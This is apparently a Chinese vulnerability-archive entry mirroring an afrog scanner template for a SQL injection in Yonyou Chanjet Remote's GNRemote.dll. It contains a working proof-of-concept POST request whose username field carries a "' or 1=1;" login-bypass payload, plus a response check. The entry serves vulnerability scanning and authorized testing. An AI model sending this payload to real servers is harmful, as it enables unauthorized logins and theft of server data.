---
title: 'yonyou-chanjet-gnremote-sql-inject: 用友 畅捷通远程通 GNRemote.dll SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: 用友 畅捷通远程通GNRemote
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-chanjet-gnremote-sql-inject.yaml
biupoc_url: https://poc.biu.life/ti/zockjCW9KoykT4YiQ9JnHeG6RbQj5FW_IaUZ4a4qNRrsSq2prYvT9TKNDY9R-CsBfm-C4PJhSEkfxBSv2eTiqiZ6d58xp-LHoY8Biv3-SWjuowFLQ927UEZCIIIWUe5kT-JGQhZZweym40TmK72Z
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E7%94%A8%E5%8F%8B-%E7%95%85%E6%8D%B7%E9%80%9A%E8%BF%9C%E7%A8%8B%E9%80%9A-GNRemote.dll-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/webapp/%E7%94%A8%E5%8F%8B/%E7%94%A8%E5%8F%8B%20%E7%95%85%E6%8D%B7%E9%80%9A%E8%BF%9C%E7%A8%8B%E9%80%9A%20GNRemote.dll%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
- https://stack.chaitin.com/poc/detail/997
- https://cn-sec.com/archives/1852427.html
- https://github.com/novysodope/fupo_for_yonyou
- https://www.cnvd.org.cn/patchInfo/show/437386
- https://blog.csdn.net/C20220511/article/details/126932210
---

# yonyou-chanjet-gnremote-sql-inject: 用友 畅捷通远程通 GNRemote.dll SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/zockjCW9KoykT4YiQ9JnHeG6RbQj5FW_IaUZ4a4qNRrsSq2prYvT9TKNDY9R-CsBfm-C4PJhSEkfxBSv2eTiqiZ6d58xp-LHoY8Biv3-SWjuowFLQ927UEZCIIIWUe5kT-JGQhZZweym40TmK72Z) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：用友 畅捷通远程通GNRemote
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

用友 畅捷通远程通 GNRemote.dll SQL注入漏洞，攻击者通过SQL注入可以获取服务器敏感信息或者使用万能密码登录设备body="远程通CHANJET_Remote"

## PoC

```yaml
id: yonyou-chanjet-gnremote-sql-inject

info:
  name: 用友 畅捷通远程通 GNRemote.dll SQL注入漏洞
  author: zan8in
  severity: high
  description: |
    用友 畅捷通远程通 GNRemote.dll SQL注入漏洞，攻击者通过SQL注入可以获取服务器敏感信息或者使用万能密码登录设备
    body="远程通CHANJET_Remote"
  reference:
    - http://wiki.peiqi.tech/wiki/webapp/%E7%94%A8%E5%8F%8B/%E7%94%A8%E5%8F%8B%20%E7%95%85%E6%8D%B7%E9%80%9A%E8%BF%9C%E7%A8%8B%E9%80%9A%20GNRemote.dll%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html

rules:
  r0:
    request:
      method: POST
      path: /GNRemote.dll?GNFunction=LoginServer&decorator=text_wrap&frombrowser=esl
      body: |
        username=%22'%20or%201%3d1%3b%22&password=%018d8cbc8bfc24f018&ClientStatus=1
    expression: response.status == 200 && '"RetCode":(\\s*?)0'.bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_yonyou-chanjet-gnremote-sql-inject-用友-畅捷通远程通-gnremote-dll-sql注入漏洞.yaml`](../../pocs/2025/2025_yonyou-chanjet-gnremote-sql-inject-用友-畅捷通远程通-gnremote-dll-sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-chanjet-gnremote-sql-inject.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E7%94%A8%E5%8F%8B-%E7%95%85%E6%8D%B7%E9%80%9A%E8%BF%9C%E7%A8%8B%E9%80%9A-GNRemote.dll-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/webapp/%E7%94%A8%E5%8F%8B/%E7%94%A8%E5%8F%8B%20%E7%95%85%E6%8D%B7%E9%80%9A%E8%BF%9C%E7%A8%8B%E9%80%9A%20GNRemote.dll%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
- https://stack.chaitin.com/poc/detail/997
- https://cn-sec.com/archives/1852427.html
- https://github.com/novysodope/fupo_for_yonyou
- https://www.cnvd.org.cn/patchInfo/show/437386
- https://blog.csdn.net/C20220511/article/details/126932210
